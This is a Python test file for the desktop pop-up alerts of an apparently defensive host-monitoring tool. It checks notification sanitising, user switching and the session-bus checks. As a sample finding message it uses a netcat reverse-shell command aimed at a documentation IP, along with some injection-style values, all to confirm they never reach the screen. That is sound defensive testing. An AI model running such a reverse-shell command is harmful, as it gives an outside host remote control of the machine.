"""Desktop alert destinations (#972): a pop-up in one user's own session, carrying only the rule, its severity and
the sensor's name. Findings and settings are fed as values; the helper is a stand-in, never a real desktop."""
from __future__ import annotations

from datetime import datetime, timezone
import json
import os
import socket
import stat
import subprocess
import tempfile

import pytest

pwd = pytest.importorskip("pwd", reason="desktop alerts are Linux only")

from megalodon import alerts
from megalodon.alerts import (AlertConfigError, AlertDestination, AlertSettings, Channel, DesktopHelperFailed,
                              HostNotice, NoDesktopSession, desktop_notice, desktop_target, parse_settings,
                              send_desktop)

NOW = datetime(2026, 11, 30, 19, 0, tzinfo=timezone.utc)
NOBODY = pwd.getpwnam("nobody")


@pytest.fixture
def helper(tmp_path, monkeypatch):
    """A stand-in notify-send at a fixed path, so the start-up check finds an executable regular file."""
    path = tmp_path / "notify-send"
    path.write_text("#!/bin/sh\nexit 0\n")
    path.chmod(0o755)
    monkeypatch.setattr(alerts, "NOTIFY_SEND", str(path))
    return path


UID, GID = os.getuid(), os.getgid()
OTHER = UID + 1000          # a uid whose folder holds a socket this test, not that uid, owns


def bus(run_user, uid):
    """A real Unix socket at <run_user>/<uid>/bus, owned by whoever runs the test: no chown, so no root needed."""
    folder = run_user / str(uid)
    folder.mkdir(parents=True, exist_ok=True)
    sock = socket.socket(socket.AF_UNIX)
    sock.bind(str(folder / "bus"))
    return sock


def own_desktop(name="screen"):
    """The destination this test's own user may configure: as root it must name a user, otherwise its own."""
    return AlertDestination(name, "desktop", user="nobody" if os.geteuid() == 0 else "")


def value(**changes):
    return {**dict(schema=alerts.SCHEMA, sensor="devil", rule_id="NEW_LISTENER", severity="HIGH",
                   detected_at="2026-11-30T19:00:00Z", attack=[], summary="", suppressed_before=0), **changes}


# ---------------------------------------------------------------- settings

def test_a_desktop_destination_takes_a_name_and_optionally_a_user():
    parsed = parse_settings({"enabled": True, "destination": [{"name": "screen", "kind": "desktop"},
                                                              {"name": "owner", "kind": "desktop", "user": "nobody"}]})
    assert [(d.name, d.kind, d.user) for d in parsed.destinations] == [("screen", "desktop", ""),
                                                                       ("owner", "desktop", "nobody")]


@pytest.mark.parametrize("item, said", [
    ({"name": "s", "kind": "desktop", "url_file": "x"}, "takes only name, kind and user, not url_file"),
    ({"name": "s", "kind": "desktop", "host": "h", "port": 514}, "not host, port"),
    ({"name": "s", "kind": "desktop", "format": "ntfy"}, "not format"),
    ({"name": "s", "kind": "desktop", "user": "Not A Name"}, "user must be a login name"),
    ({"name": "s", "kind": "desktop", "user": "-rf"}, "user must be a login name"),
    ({"name": "s", "kind": "webhook", "url_file": "x", "user": "nobody"}, "user is a desktop setting"),
    ({"name": "s", "kind": "desktop", "user": ["nobody"]}, "alerts.destination.user has the wrong type"),
    ({"name": "s", "kind": "email"}, "kind must be webhook, syslog or desktop"),
])
def test_a_desktop_destination_with_anything_else_is_refused(item, said):
    with pytest.raises(AlertConfigError, match=said.replace("[", r"\[")):
        parse_settings({"destination": [item]})


# ---------------------------------------------------------------- whose desktop, checked at start-up

def test_as_root_the_destination_names_a_user_other_than_root(helper):
    assert desktop_target(AlertDestination("s", "desktop", user="nobody"), euid=0) == \
        (NOBODY.pw_uid, NOBODY.pw_gid, True)
    for user, said in (("", "names the user whose desktop shows it"), ("root", "cannot be root"),
                       ("nosuchuser", "there is no user nosuchuser")):
        with pytest.raises(AlertConfigError, match=said):
            desktop_target(AlertDestination("s", "desktop", user=user), euid=0)


def test_as_a_user_it_is_their_own_desktop_and_never_another_users(helper):
    uid = NOBODY.pw_uid
    assert desktop_target(AlertDestination("s", "desktop"), euid=uid) == (uid, os.getegid(), False)
    assert desktop_target(AlertDestination("s", "desktop", user="nobody"), euid=uid)[2] is False
    with pytest.raises(AlertConfigError, match="only root can show alerts on another user's desktop"):
        desktop_target(AlertDestination("s", "desktop", user="root"), euid=uid)


def test_without_the_helper_or_off_linux_the_destination_is_refused(tmp_path, monkeypatch):
    destination = AlertDestination("s", "desktop", user="nobody")
    for path, mode in ((tmp_path / "absent", None), (tmp_path / "plain", 0o644), (tmp_path, None)):
        if mode is not None:
            path.write_text("")
            path.chmod(mode)
        monkeypatch.setattr(alerts, "NOTIFY_SEND", str(path))
        with pytest.raises(AlertConfigError, match=r"need .* \(package libnotify-bin\)"):
            desktop_target(destination, euid=0)
    monkeypatch.setattr(alerts.sys, "platform", "darwin")
    with pytest.raises(AlertConfigError, match="desktop alerts need Linux"):
        desktop_target(destination, euid=0)


# ---------------------------------------------------------------- what it shows

def test_the_notice_shows_the_rule_severity_and_sensor_only():
    title, body, urgency = desktop_notice(value(src_ip="203.0.113.9", dst_ip="192.0.2.1",
                                                message="nc -e /bin/sh 203.0.113.9", summary="text",
                                                digest="a" * 64))
    assert (title, urgency) == ("MEGALODON HIGH NEW_LISTENER", "normal")
    assert body == "A new HIGH finding on devil. Open MEGALODON (the HUD, or timeline list) to review it."
    assert desktop_notice(value(severity="CRITICAL"))[2] == "critical"
    assert desktop_notice(value(suppressed_before=3))[1].endswith(
        " 3 earlier findings were not shown (rate limit or full queue).")


@pytest.mark.parametrize("field, bad, shown", [
    ("rule_id", "<b>X</b>", "FINDING"), ("rule_id", "NEW_LISTENER --icon=/x", "FINDING"),
    ("rule_id", "new_listener", "FINDING"), ("sensor", "devil<a href=x>", "this computer"),
    ("sensor", "a b", "this computer"), ("severity", "EXTREME", "HIGH"),
])
def test_text_outside_the_closed_sets_never_reaches_the_screen(field, bad, shown):
    title, body, _urgency = desktop_notice(value(**{field: bad}))
    assert bad not in title + body and shown in title + body


def test_the_test_alert_says_it_is_a_test():
    assert desktop_notice(value(), probe=True) == (
        "MEGALODON alert test", "A test from MEGALODON alerts test. No finding occurred.", "low")


# ---------------------------------------------------------------- sending

class Runner:
    def __init__(self, code=0, error=None):
        self.calls, self.code, self.error = [], code, error

    def __call__(self, argv, **kwargs):
        self.calls.append((argv, kwargs))
        if self.error:
            raise self.error
        return subprocess.CompletedProcess(argv, self.code)


def test_it_runs_the_fixed_helper_on_the_users_own_bus_as_that_user(tmp_path, monkeypatch, helper):
    monkeypatch.setattr(alerts, "RUN_USER", str(tmp_path / "run"))
    held = bus(tmp_path / "run", UID)
    runner = Runner()                     # a stand-in: the user switch itself is the live test's, as root
    send_desktop((UID, 4400, True), ("MEGALODON HIGH X", "body", "normal"), runner=runner)
    held.close()
    (argv, kwargs), = runner.calls
    assert argv == [str(helper), "--app-name=MEGALODON", "--urgency=normal", "--expire-time=10000", "--",
                    "MEGALODON HIGH X", "body"]
    assert kwargs["env"] == {"PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "XDG_RUNTIME_DIR": f"{tmp_path}/run/{UID}",
                             "DBUS_SESSION_BUS_ADDRESS": f"unix:path={tmp_path}/run/{UID}/bus"}
    assert (kwargs["user"], kwargs["group"], kwargs["extra_groups"]) == (UID, 4400, [])
    assert kwargs["cwd"] == "/" and kwargs["close_fds"] and kwargs["timeout"] == alerts.TIMEOUT_SECONDS
    assert all(kwargs[k] is subprocess.DEVNULL for k in ("stdin", "stdout", "stderr"))


def test_its_own_desktop_runs_the_helper_without_switching_user(tmp_path, monkeypatch, helper):
    monkeypatch.setattr(alerts, "RUN_USER", str(tmp_path / "run"))
    held = bus(tmp_path / "run", UID)
    runner = Runner()
    send_desktop((UID, GID, False), ("t", "b", "normal"), runner=runner)
    held.close()
    assert not {"user", "group", "extra_groups"} & set(runner.calls[0][1])


def test_no_session_bus_of_the_users_own_is_no_desktop_session(tmp_path, monkeypatch, helper):
    monkeypatch.setattr(alerts, "RUN_USER", str(tmp_path / "run"))
    runner = Runner()
    with pytest.raises(NoDesktopSession):                                   # logged out: no bus
        send_desktop((UID, GID, False), ("t", "b", "normal"), runner=runner)
    (tmp_path / f"run/{UID}").mkdir(parents=True)
    (tmp_path / f"run/{UID}/bus").write_text("")                            # a file, not a socket
    with pytest.raises(NoDesktopSession):
        send_desktop((UID, GID, False), ("t", "b", "normal"), runner=runner)
    (tmp_path / f"run/{UID}/bus").unlink()
    (tmp_path / f"run/{UID}/bus").symlink_to(tmp_path / "elsewhere")        # a link
    with pytest.raises(NoDesktopSession):
        send_desktop((UID, GID, False), ("t", "b", "normal"), runner=runner)
    held = bus(tmp_path / "run", OTHER)                                     # a socket OTHER does not own
    with pytest.raises(NoDesktopSession):
        send_desktop((OTHER, GID, True), ("t", "b", "normal"), runner=runner)
    held.close()
    assert runner.calls == [], "the helper never runs without the user's own bus"


@pytest.mark.parametrize("runner", [Runner(code=1), Runner(error=subprocess.TimeoutExpired("notify-send", 5)),
                                    Runner(error=subprocess.SubprocessError("x"))])
def test_a_helper_that_fails_or_hangs_is_a_failed_delivery(tmp_path, monkeypatch, helper, runner):
    monkeypatch.setattr(alerts, "RUN_USER", str(tmp_path / "run"))
    held = bus(tmp_path / "run", UID)
    with pytest.raises(DesktopHelperFailed):
        send_desktop((UID, GID, False), ("t", "b", "normal"), runner=runner)
    held.close()


def test_a_delivery_with_no_session_is_counted_failed_and_retried_not_raised(helper, monkeypatch, tmp_path):
    monkeypatch.setattr(alerts, "RUN_USER", str(tmp_path / "run"))
    settings = AlertSettings(enabled=True, destinations=(own_desktop(),))
    channel = Channel(settings.destinations[0], settings, sleep=lambda _s: None)
    notice = HostNotice("NEW_LISTENER", "HIGH", NOW, "m")
    assert channel.deliver(notice) is False
    assert (channel.stats["failed"], channel.stats["last_error"]) == (1, "NoDesktopSession")


def test_alerts_test_marks_only_the_desktop_probe_as_a_test(helper, monkeypatch):
    seen = []
    settings = AlertSettings(enabled=True, destinations=(own_desktop(),))
    assert alerts.test_destinations(settings, transport=seen.append)["screen"] == dict(ok=True, error=None)
    assert seen[0]["test"] is True
    channel = Channel(settings.destinations[0], settings, transport=seen.append)
    channel.deliver(HostNotice("NEW_LISTENER", "HIGH", NOW, alerts.PROBE_MESSAGE))
    assert "test" not in seen[1], "a finding is never shown as a test, whatever its message says"


# ---------------------------------------------------------------- live: a real user switch and a real socket

@pytest.mark.skipif(os.geteuid() != 0, reason="switching to another user needs root")
def test_live_as_root_the_helper_runs_as_the_desktop_user_alone(monkeypatch):
    """A real `nobody` account, a real socket it owns, and a stand-in helper that records who ran it, with which
    groups, environment and arguments: everything but the desktop itself."""
    top, groups = tempfile.mkdtemp(), os.getgroups()
    os.setgroups([0, 4, 27])        # root's own groups, which the helper must not keep
    try:
        os.chmod(top, 0o755)
        out = os.path.join(top, "out")
        os.mkdir(out)
        os.chown(out, NOBODY.pw_uid, NOBODY.pw_gid)
        helper = os.path.join(top, "notify-send")
        with open(helper, "w") as handle:
            handle.write('#!/bin/sh\n{ id -u; id -G; env | sort; printf "%s\\n" "$@"; } > ' + out + "/seen\n")
        os.chmod(helper, 0o755)
        run = os.path.join(top, "run")
        os.mkdir(run)
        os.chmod(run, 0o755)
        monkeypatch.setattr(alerts, "NOTIFY_SEND", helper)
        monkeypatch.setattr(alerts, "RUN_USER", run)
        os.mkdir(os.path.join(run, str(NOBODY.pw_uid)))
        held = socket.socket(socket.AF_UNIX)
        held.bind(os.path.join(run, str(NOBODY.pw_uid), "bus"))
        os.chown(os.path.join(run, str(NOBODY.pw_uid), "bus"), NOBODY.pw_uid, -1)
        settings = AlertSettings(enabled=True, sensor_name="devil",
                                 destinations=(AlertDestination("screen", "desktop", user="nobody"),))
        channel = Channel(settings.destinations[0], settings, sleep=lambda _s: None)
        assert channel.deliver(HostNotice("NEW_LISTENER", "CRITICAL", NOW, "nc -e /bin/sh 203.0.113.9")) is True
        held.close()
        lines = open(os.path.join(out, "seen")).read().splitlines()
        assert lines[0] == str(NOBODY.pw_uid) and lines[1] == str(NOBODY.pw_gid), "nobody alone, no root groups"
        env = {line.split("=", 1)[0] for line in lines if "=" in line and not line.startswith("--")}
        assert {f"DBUS_SESSION_BUS_ADDRESS=unix:path={run}/{NOBODY.pw_uid}/bus",
                f"XDG_RUNTIME_DIR={run}/{NOBODY.pw_uid}", "LANG=C.UTF-8"} <= set(lines)
        assert env <= {"DBUS_SESSION_BUS_ADDRESS", "XDG_RUNTIME_DIR", "LANG", "PATH", "PWD", "SHLVL", "_"}, env
        assert lines[-6:] == ["--app-name=MEGALODON", "--urgency=critical", "--expire-time=10000", "--",
                              "MEGALODON CRITICAL NEW_LISTENER",
                              "A new CRITICAL finding on devil. Open MEGALODON (the HUD, or timeline list) to review it."]
        assert not any("203.0.113.9" in line for line in lines), "the finding's message never reaches the screen"
    finally:
        os.setgroups(groups)
        subprocess.run(["rm", "-rf", "--", top], check=False)


def test_schedule_checks_a_desktop_destination_before_it_installs(tmp_path, monkeypatch):
    """`schedule plan` and `install` (#969) read the destination as the jobs will start it: without the helper they
    say so; with it, a root install naming the desktop user is ready."""
    from megalodon import schedule
    home = tmp_path / "home"
    (home / ".config/megalodon").mkdir(parents=True)
    user = 'user = "nobody"\n' if os.geteuid() == 0 else ""          # root's settings name the desktop user
    (home / ".config/megalodon/settings.toml").write_text(
        '[alerts]\nenabled = true\n[[alerts.destination]]\nname = "screen"\nkind = "desktop"\n' + user)
    monkeypatch.setenv("HOME", str(home))
    jobs = [j for j in schedule.JOBS if j.name == "ancestry"]
    monkeypatch.setattr(alerts, "NOTIFY_SEND", str(tmp_path / "absent"))
    assert schedule.alerts_missing(jobs).endswith(f"cannot be used: alert destination screen: desktop alerts need "
                                                  f"{tmp_path}/absent (package libnotify-bin)")
    present = tmp_path / "notify-send"
    present.write_text("#!/bin/sh\n")
    present.chmod(0o755)
    monkeypatch.setattr(alerts, "NOTIFY_SEND", str(present))
    assert schedule.alerts_missing(jobs) is None
